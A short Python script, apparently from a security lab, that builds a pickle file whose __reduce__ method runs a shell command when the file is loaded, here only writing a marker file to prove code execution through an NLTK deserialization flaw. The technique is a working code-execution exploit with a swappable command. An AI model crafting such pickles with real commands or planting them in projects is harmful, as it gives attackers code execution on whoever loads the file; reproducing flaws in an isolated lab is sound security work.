"""Create a benign pickle fixture for the isolated NLTK CVE lab.

The payload writes only a fixed marker file under the target process temp dir.
It is intended for the local broken-branch Docker lab only.
"""
import pathlib
import pickle
import subprocess
import tempfile


MARKER_PATH = pathlib.Path(tempfile.gettempdir()) / "nltk-cve-78683-lab-proof.txt"


class MarkerPayload:
    def __reduce__(self):
        command = f"printf NLTK-CVE-78683-OK > {MARKER_PATH}"
        return (
            subprocess.check_output,
            (["/bin/sh", "-c", command],),
        )


output = pathlib.Path("lab-model.pkl")
output.write_bytes(pickle.dumps(MarkerPayload()))
print(f"Created {output.resolve()} ({output.stat().st_size} bytes)")
